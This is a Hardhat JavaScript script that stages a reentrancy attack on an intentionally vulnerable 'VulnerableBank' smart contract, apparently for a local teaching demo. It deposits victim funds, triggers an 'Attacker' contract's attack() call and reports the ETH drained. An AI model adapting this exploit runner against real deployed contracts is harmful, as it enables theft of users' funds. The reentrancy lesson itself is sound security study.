const { ethers } = require("hardhat");

async function main() {
  console.log("=== Attacker Contract Interaction Script ===\n");

  // Get signers
  const signers = await ethers.getSigners();
  const deployer = signers[0];
  const attacker = signers[1] || signers[0];
  const victim = signers[2] || signers[0];
  
  console.log("Deployer address:", deployer.address);
  console.log("Attacker address:", attacker.address);
  console.log("Victim address:", victim.address);

  // Contract addresses (update these with your deployed addresses)
  const VULNERABLE_BANK_ADDRESS = "0x66Df73a035ea04f3FF7345D9C13D48FD53Bd32aE"; // Update this!
  const ATTACKER_CONTRACT_ADDRESS = "0xE3F224933748E26d5BD4A6DA27B3706ADf96CD47"; // Update this!

  // Connect to contracts
  const VulnerableBank = await ethers.getContractFactory("VulnerableBank");
  const vulnerableBank = VulnerableBank.attach(VULNERABLE_BANK_ADDRESS);

  const Attacker = await ethers.getContractFactory("Attacker");
  const attackerContract = Attacker.attach(ATTACKER_CONTRACT_ADDRESS);

  console.log("\n=== Initial State ===");
  console.log("VulnerableBank address:", vulnerableBank.address);
  console.log("Attacker contract address:", attackerContract.address);
  console.log("VulnerableBank balance:", ethers.utils.formatEther(await ethers.provider.getBalance(VULNERABLE_BANK_ADDRESS)), "ETH");
  console.log("Attacker contract balance:", ethers.utils.formatEther(await attackerContract.getBalance()), "ETH");

  console.log("\n=== Setting Up Attack Scenario ===");

  try {
    // 1. Ensure VulnerableBank has funds (victim deposits)
    console.log("\n1. Victim making deposits to VulnerableBank...");
    const victimDeposit1 = await vulnerableBank.connect(victim).deposit({ value: ethers.utils.parseEther("5") });
    console.log("📝 Victim deposit transaction hash:", victimDeposit1.hash);
    await victimDeposit1.wait();
    console.log("✅ Victim deposited 5 ETH");

    const deployerDeposit = await vulnerableBank.connect(deployer).deposit({ value: ethers.utils.parseEther("3") });
    console.log("📝 Deployer deposit transaction hash:", deployerDeposit.hash);
    await deployerDeposit.wait();
    console.log("✅ Deployer deposited 3 ETH");

    // Check balances
    console.log("\n=== Pre-Attack Balances ===");
    console.log("VulnerableBank total balance:", ethers.utils.formatEther(await ethers.provider.getBalance(VULNERABLE_BANK_ADDRESS)), "ETH");
    console.log("Victim's bank balance:", ethers.utils.formatEther(await vulnerableBank.getBalance(victim.address)), "ETH");
    console.log("Deployer's bank balance:", ethers.utils.formatEther(await vulnerableBank.getBalance(deployer.address)), "ETH");
    console.log("Attacker's ETH balance:", ethers.utils.formatEther(await attacker.getBalance()), "ETH");
    console.log("Attacker contract balance:", ethers.utils.formatEther(await attackerContract.getBalance()), "ETH");

  } catch (error) {
    console.error("❌ Error during setup:", error.message);
    return;
  }

  console.log("\n=== Executing Reentrancy Attack ===");

  try {
    // 2. Execute the attack
    console.log("\n🚨 Launching reentrancy attack with 1 ETH...");
    
    const attackAmount = ethers.utils.parseEther("1");
    console.log("Attack amount:", ethers.utils.formatEther(attackAmount), "ETH");

    // Call attack function with value
    const attackTx = await attackerContract.connect(attacker).attack({ 
      value: attackAmount,
      gasLimit: 500000 // Set gas limit to prevent out of gas
    });
    
    console.log("📝 Attack transaction hash:", attackTx.hash);
    const receipt = await attackTx.wait();
    console.log("✅ Attack transaction mined in block:", receipt.blockNumber);
    console.log("Gas used:", receipt.gasUsed.toString());

  } catch (error) {
    console.error("❌ Attack failed:", error.message);
    
    // Try to get more details about the failure
    if (error.transaction) {
      console.log("Failed transaction hash:", error.transaction.hash);
    }
  }

  console.log("\n=== Post-Attack Analysis ===");

  try {
    // Check balances after attack
    const bankBalanceAfter = await ethers.provider.getBalance(VULNERABLE_BANK_ADDRESS);
    const attackerContractBalanceAfter = await attackerContract.getBalance();
    const attackerBalanceAfter = await attacker.getBalance();
    const victimBankBalanceAfter = await vulnerableBank.getBalance(victim.address);

    console.log("VulnerableBank balance after attack:", ethers.utils.formatEther(bankBalanceAfter), "ETH");
    console.log("Attacker contract balance after attack:", ethers.utils.formatEther(attackerContractBalanceAfter), "ETH");
    console.log("Attacker's ETH balance after attack:", ethers.utils.formatEther(attackerBalanceAfter), "ETH");
    console.log("Victim's bank balance after attack:", ethers.utils.formatEther(victimBankBalanceAfter), "ETH");

    // Calculate stolen amount
    const stolenAmount = attackerContractBalanceAfter;
    console.log("\n💰 Potentially stolen amount:", ethers.utils.formatEther(stolenAmount), "ETH");

    if (stolenAmount.gt(ethers.utils.parseEther("1"))) {
      console.log("🚨 REENTRANCY ATTACK SUCCESSFUL! More ETH extracted than initially deposited.");
    } else {
      console.log("ℹ️  Attack may have been prevented or limited.");
    }

  } catch (error) {
    console.error("❌ Error during post-attack analysis:", error.message);
  }

  console.log("\n=== Additional Attacker Contract Functions ===");

  try {
    // Test getBalance function
    console.log("\n1. Testing getBalance() function...");
    const contractBalance = await attackerContract.getBalance();
    console.log("✅ Contract balance via getBalance():", ethers.utils.formatEther(contractBalance), "ETH");

    // Test direct balance check
    const directBalance = await ethers.provider.getBalance(attackerContract.address);
    console.log("✅ Contract balance via provider:", ethers.utils.formatEther(directBalance), "ETH");

    // Verify they match
    if (contractBalance.eq(directBalance)) {
      console.log("✅ Balance methods match");
    } else {
      console.log("⚠️  Balance methods don't match");
    }

  } catch (error) {
    console.error("❌ Error testing additional functions:", error.message);
  }

  console.log("\n=== Attack Scenario Complete ===");
  console.log("📊 Summary:");
  console.log("- VulnerableBank demonstrates the reentrancy vulnerability");
  console.log("- Attacker contract exploits the vulnerable withdrawCtmBalance() function");
  console.log("- The attack works by calling back into the contract before state is updated");
  console.log("- This allows draining more funds than originally deposited");
  
  console.log("\n✅ Attacker interaction script completed!");
}

main()
  .then(() => process.exit(0))
  .catch((error) => {
    console.error("Script failed:", error);
    process.exit(1);
  });
